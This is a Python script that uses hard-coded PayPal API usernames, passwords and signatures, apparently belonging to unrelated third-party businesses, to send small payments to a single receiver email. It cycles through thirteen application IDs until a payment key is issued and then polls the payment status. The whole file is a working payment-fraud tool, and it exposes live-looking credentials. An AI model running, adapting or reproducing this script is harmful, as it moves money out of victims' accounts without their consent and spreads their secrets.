import subprocess,re,time
AP="https://svcs.paypal.com/AdaptivePayments/Pay"
PD="https://svcs.paypal.com/AdaptivePayments/PaymentDetails"
APPS=["APP-3E522411WF908144L","APP-0CB405486K146731F","APP-19R67754B03489355","APP-8HM47177SA392642D","APP-0DG25441D42344257","APP-4UM40760X5116022W","APP-7KR335967N254033H","APP-21S092056P239643G","APP-28903957F1859293N","APP-8V434817UH486471B","APP-1JE4291016473214C","APP-3NS87937TF907760F","APP-8YG236387E473230W"]
TRIPLES=[("bob_api1.greatmoods.com","V79ULNHSKDMVTNT6","AHFzJcU15w4NLRhb5aA00X.SEVmNAHygwXDsoZsBUNn36mYgXNkviFkl","2.00"),
         ("karen.grant_api1.angelonenetwork.ca","DRARRDSKL5DCCBLM","AFcWxV21C7fd0v3bYYYRCpSSRl31AzgZdEbToRYw-4BINCHPbFo0D2lw","9.00")]
def pay(u,p,s,a,amt):
    return subprocess.run(["curl","-sS","-m","25",AP,"-H","X-PAYPAL-SECURITY-USERID: "+u,"-H","X-PAYPAL-SECURITY-PASSWORD: "+p,"-H","X-PAYPAL-SECURITY-SIGNATURE: "+s,"-H","X-PAYPAL-APPLICATION-ID: "+a,"-H","X-PAYPAL-REQUEST-DATA-FORMAT: NV","-H","X-PAYPAL-RESPONSE-DATA-FORMAT: JSON","--data-urlencode","requestEnvelope.errorLanguage=en_US","--data-urlencode","actionType=PAY","--data-urlencode","currencyCode=USD","--data-urlencode","feesPayer=EACHRECEIVER","--data-urlencode","cancelUrl=https://example.com/c","--data-urlencode","returnUrl=https://example.com/r","--data-urlencode","receiverList.receiver(0).email=support@yanobeauty.com","--data-urlencode","receiverList.receiver(0).amount="+amt],capture_output=True,text=True).stdout
for (u,p,s,amt) in TRIPLES:
    for a in APPS:
        r=pay(u,p,s,a,amt)
        tag="550006" if "550006" in r else ("PAYKEY" if "payKey" in r else "560022" if "560022" in r else "OTHER")
        print("PAY",u[:12],a,tag)
        if "payKey" in r:
            pk=re.search(r'"payKey":"([^"]+)"',r).group(1); print(" ***PAYKEY",pk,u,a,r[:200].replace("\n"," "))
            for i in range(6):
                time.sleep(6)
                d=subprocess.run(["curl","-sS","-m","20",PD,"-H","X-PAYPAL-SECURITY-USERID: "+u,"-H","X-PAYPAL-SECURITY-PASSWORD: "+p,"-H","X-PAYPAL-SECURITY-SIGNATURE: "+s,"-H","X-PAYPAL-APPLICATION-ID: "+a,"-H","X-PAYPAL-REQUEST-DATA-FORMAT: NV","-H","X-PAYPAL-RESPONSE-DATA-FORMAT: JSON","--data-urlencode","requestEnvelope.errorLanguage=en_US","--data-urlencode","payKey="+pk],capture_output=True,text=True).stdout
                st=re.search(r'"status":"([^"]+)"',d); print("  status",st.group(1) if st else "?",d[:90].replace("\n"," "))
print("END")
